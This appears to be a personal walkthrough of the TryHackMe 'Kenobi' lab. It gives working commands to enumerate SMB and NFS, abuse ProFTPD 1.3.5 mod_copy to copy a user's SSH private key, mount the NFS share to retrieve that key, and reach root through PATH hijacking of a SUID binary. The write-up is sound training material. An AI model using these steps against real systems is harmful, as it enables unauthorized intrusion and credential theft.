# Kenobi

- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Link:** https://tryhackme.com/room/kenobi
- **Plan phase:** Phase 1 — Linux + Web fundamentals
- **Date:** 2026-12-11
- **Time spent:** ~1h

## SUMMARY
Linux box exposing SMB, a vulnerable ProFTPD 1.3.5, and NFS. An anonymous SMB share leaks info. ProFTPD's mod_copy (SITE CPFR/CPTO) lets an unauthenticated client copy kenobi's SSH private key into the NFS-exported /var. Mounting the NFS share retrieves the key → SSH as kenobi. A SUID binary /usr/bin/menu calls commands without absolute paths → PATH hijacking to root.

## RECON

```bash
nmap -sC -sV <IP>
```

**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | ProFTPD 1.3.5 | mod_copy vulnerable |
| 22 | SSH | OpenSSH | |
| 80 | HTTP | Apache | |
| 111 | rpcbind | | NFS |
| 139/445 | SMB | Samba 4.3.11 | anonymous share |
| 2049 | NFS | | /var exported |

## ENUMERATION
SMB shares:
```bash
smbclient -L //<IP>/ -N          # 3 shares: anonymous, IPC$, print$
smbclient //<IP>/anonymous -N    # get log.txt
```
log.txt reveals an SSH key was generated for **kenobi** and that FTP = ProFTPD on port 21.

ProFTPD version via banner:
```bash
nc <IP> 21                       # 220 ProFTPD 1.3.5 Server
searchsploit proftpd 1.3.5       # mod_copy RCE
```

NFS exports:
```bash
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount <IP>   # /var is mountable
```

## INITIAL ACCESS (FOOTHOLD)
Use ProFTPD mod_copy (unauthenticated SITE CPFR/CPTO) to copy kenobi's private key into the NFS-exported /var:
```bash
nc <IP> 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```
Mount the NFS share and grab the key:
```bash
mkdir /mnt/kenobiNFS
mount <IP>:/var /mnt/kenobiNFS
cp /mnt/kenobiNFS/tmp/id_rsa .
chmod 600 id_rsa
ssh -i id_rsa kenobi@<IP>
```
User flag in /home/kenobi/user.txt.

## PRIVILEGE ESCALATION
Find SUID binaries:
```bash
find / -perm -u=s -type f 2>/dev/null
# /usr/bin/menu  <-- custom SUID binary
```
`strings /usr/bin/menu` shows it calls `curl`, `uname`, `ifconfig` **without absolute paths** → PATH hijacking:
```bash
cd /tmp
echo '/bin/sh' > curl        # fake "curl" = a shell
chmod 777 curl
export PATH=/tmp:$PATH        # /tmp searched first
/usr/bin/menu                 # pick option 1 (status check -> calls "curl")
# -> root shell
id                            # uid=0(root)
cat /root/root.txt
```

## FLAGS
- [x] user → /home/kenobi/user.txt
- [x] root → /root/root.txt

## LESSONS LEARNED
- New techniques: ProFTPD mod_copy (SITE CPFR/CPTO) to copy arbitrary files unauthenticated; NFS mount to exfiltrate files; **PATH hijacking** — a SUID binary calling a command without absolute path lets you supply a malicious one via $PATH.
- Enumeration notes: `smbclient -L` for shares; `nc <ip> 21` for FTP banner; `nmap --script nfs-*` for NFS exports; `strings <binary>` to see what a SUID binary calls.
- Add to Obsidian: PATH hijacking checklist — `strings` the SUID binary → if it calls commands by name (no /usr/bin/), hijack via a fake binary + `export PATH=/tmp:$PATH`.

## REFERENCES
- https://tryhackme.com/room/kenobi
- https://www.exploit-db.com/exploits/36803 (ProFTPd mod_copy)